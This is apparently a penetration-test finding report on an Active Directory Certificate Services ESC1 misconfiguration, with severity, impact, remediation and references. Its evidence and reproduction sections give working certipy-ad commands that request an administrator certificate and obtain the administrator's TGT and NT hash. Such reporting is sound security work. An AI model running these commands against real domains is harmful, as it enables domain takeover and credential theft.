# Finding: `Certificate template allows any user to impersonate a Domain Admin (ESC1)`

- **Severity:** Critical
- **Affected asset(s):** `CORP-CA` on `ca01.corp.example`, template `UserAuthCert`
- **Status:** Open
- **ATT&CK:**
- **htpx:** adcs-esc1-certipy

## Summary

A certificate template lets the person requesting a certificate choose whose
identity it proves. Any employee can ask for a certificate that says they are the
domain administrator and then log in as that administrator.

## Impact

Full compromise of the `corp.example` domain from any authenticated account, with
a credential (the certificate) that survives password resets for its one-year
validity.

## Evidence

`certipy-ad find -vulnerable` reported `UserAuthCert` as ESC1: Domain Users may
enroll, the template has Client Authentication EKU, and
`CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` is set.

```sh
certipy-ad req -u jdoe@corp.example -p '<redacted>' -ca CORP-CA \
  -template UserAuthCert -upn administrator@corp.example -target ca01.corp.example
certipy-ad auth -pfx administrator.pfx -dc-ip 192.0.2.10
```

The `auth` step returned a TGT and the NT hash for `administrator`.

## Reproduction

1. Run `certipy-ad find -vulnerable` as any domain user.
2. Request a certificate from `UserAuthCert` with `-upn administrator@corp.example`.
3. Authenticate with the issued PFX to obtain the administrator's TGT and NT hash.

## Remediation

- Clear "Supply in the request" on the `UserAuthCert` template, or restrict
  enrollment to a small security group and require CA manager approval.
- Revoke every certificate issued from the template since it was published and
  review CA event 4886/4887 logs for prior abuse.

## References

- <https://posts.specterops.io/certified-pre-owned-d95910965cd2>
